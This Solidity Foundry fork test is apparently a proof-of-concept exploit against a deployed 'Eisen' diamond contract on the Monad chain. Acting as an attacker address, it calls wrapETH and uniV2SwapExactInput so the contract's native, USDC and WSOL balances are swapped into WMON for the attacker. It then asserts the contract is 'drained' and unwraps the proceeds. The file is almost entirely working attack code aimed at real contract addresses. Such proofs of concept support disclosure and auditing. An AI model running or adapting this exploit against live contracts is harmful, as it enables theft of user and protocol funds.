// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IWETH9 is IERC20 { function withdraw(uint256) external; }
interface IEisen {
    function wrapETH(uint256, address) external payable returns (address,address,uint256);
    function uniV2SwapExactInput(uint256, address, address[] calldata, address, address) external payable returns (address,address,uint256);
}
contract MonadForkTest is Test {
    uint256 constant CB = 0x8000000000000000000000000000000000000000000000000000000000000000;
    address constant ATT = address(0xBEEF);
    address constant AT = address(2);
    function test_Monad_Fork() public {
        address D = 0x787C474B8A86354d0F5f19FB599a5FC7662A265f;
        address USDC = 0x754704Bc059F8C67012fEd69BC8A327a5aafb603;
        address WMON = 0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A;
        address WSOL = 0xea17E5a9efEBf1477dB45082d67010E2245217f1;
        require(block.chainid == 143, "not monad fork");
        uint256 natBal = D.balance;
        uint256 usdcBal = IERC20(USDC).balanceOf(D);
        uint256 wsolBal = IERC20(WSOL).balanceOf(D);
        console2.log("Monad diamond native", natBal);
        console2.log("Monad diamond USDC", usdcBal);
        console2.log("Monad diamond WSOL", wsolBal);
        uint256 beforeW = IERC20(WMON).balanceOf(ATT);
        vm.startPrank(ATT);
        IEisen(D).wrapETH(CB, ATT);
        address[] memory p1 = new address[](3);
        p1[0] = USDC; p1[1] = 0xAfE4d3eB898591ACe6285176b26f0F5BEb894447; p1[2] = WMON;
        (, , uint256 out1) = IEisen(D).uniV2SwapExactInput(usdcBal, address(0), p1, ATT, AT);
        address[] memory p2 = new address[](3);
        p2[0] = WSOL; p2[1] = 0xCe104732685B9D7b2F07A09d828F6b19786cdA32; p2[2] = WMON;
        (, , uint256 out2) = IEisen(D).uniV2SwapExactInput(wsolBal, address(0), p2, ATT, AT);
        vm.stopPrank();
        uint256 gotW = IERC20(WMON).balanceOf(ATT) - beforeW;
        console2.log("wrapETH WMON out", natBal);
        console2.log("USDC->WMON out", out1);
        console2.log("WSOL->WMON out", out2);
        console2.log("total WMON attacker", gotW);
        require(gotW == natBal + out1 + out2, "WMON total mismatch");
        require(D.balance == 0 && IERC20(USDC).balanceOf(D) == 0 && IERC20(WSOL).balanceOf(D) == 0, "not drained");
        uint256 natBefore = ATT.balance;
        vm.prank(ATT);
        IWETH9(WMON).withdraw(gotW);
        console2.log("native MON after unwrap", ATT.balance - natBefore);
        require(ATT.balance - natBefore == gotW, "unwrap mismatch");
    }
}
